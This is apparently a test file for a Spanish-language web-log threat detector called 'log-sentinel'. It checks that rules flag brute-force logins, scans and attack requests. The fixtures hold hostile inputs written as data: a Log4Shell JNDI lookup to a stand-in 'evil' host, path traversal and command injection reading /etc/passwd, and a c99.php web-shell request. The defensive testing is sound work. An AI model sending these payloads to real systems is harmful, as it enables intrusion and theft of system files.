const fs=require('fs');const html=fs.readFileSync(__dirname+'/index.html','utf8');
const js=html.match(/<script>([\s\S]*)<\/script>/)[1];const m={exports:{}};new Function('module','exports',js)(m,m.exports);
const {analyze,resumen,RULES,EJEMPLO}=m.exports;const assert=require('assert');
let n=0;const ok=(c,msg)=>{assert.ok(c,msg);n++;};
// verde
ok(analyze('203.0.113.7 - - "GET / HTTP/1.1" 200 5123').level==='VERDE','verde limpio');
ok(analyze('').hits.length===0,'vacío sin avisos');
// amarillo: pocos fallos + sensitive
const am=analyze('Failed password for root from 1.2.3.4\nGET /.env HTTP/1.1" 404');
ok(am.level==='AMARILLO','amarillo: '+am.level+' '+am.score);
// rojo ejemplo guiado
const ej=analyze(EJEMPLO);
ok(ej.level==='ROJO','ejemplo rojo');
ok(ej.hits.some(h=>h.id==='login-after-brute'),'login tras fuerza bruta');
ok(ej.hits.some(h=>h.id==='sqli'),'sqli en ejemplo');
ok(ej.hits.some(h=>h.id==='wp-brute'),'wp brute en ejemplo');
// detecciones nuevas
ok(analyze('GET /../../etc/passwd').hits.some(h=>h.id==='traversal'),'traversal');
ok(analyze('GET /?x=${jndi:ldap://evil/a}').hits.some(h=>h.id==='log4shell'),'log4shell');
ok(analyze('"GET /c99.php" 200').hits.some(h=>h.id==='webshell'),'webshell');
ok(analyze('GET /x?cmd=;cat /etc/passwd').hits.length>=1,'cmdinj o traversal');
const scan=analyze(Array.from({length:16},(_,i)=>'9.9.9.9 - - "GET /ruta'+i+' HTTP/1.1" 404 153').join('\n'));
ok(scan.hits.some(h=>h.id==='scan404'),'scan 404');
ok(!analyze(Array.from({length:10},(_,i)=>'9.9.9.9 - - "GET /ruta'+i+' HTTP/1.1" 404 153').join('\n')).hits.some(h=>h.id==='scan404'),'scan 404 bajo umbral no dispara');
// fuerza bruta sin entrada no marca login-after-brute
const bf=analyze(Array(6).fill('Failed password for admin from 5.5.5.5').join('\n'));
ok(bf.hits.some(h=>h.id==='bruta')&&!bf.hits.some(h=>h.id==='login-after-brute'),'bruta sin entrada');
// toda regla explicable para leigo
for(const r of RULES)ok(r.que&&r.importa&&r.hacer&&r.label,'regla sin explicación: '+r.id);
ok(resumen(analyze('')).emoji==='🟢'&&resumen(ej).emoji==='🔴','resumen semáforo');
// guía y arrastar presentes en la página
for(const s of ['Ver un ejemplo','¿Dónde está mi registro?','Arrastra aquí','WordPress','tienda','drop'])ok(html.includes(s),'falta en página: '+s);
console.log('log-sentinel v2 tests OK ('+n+')');
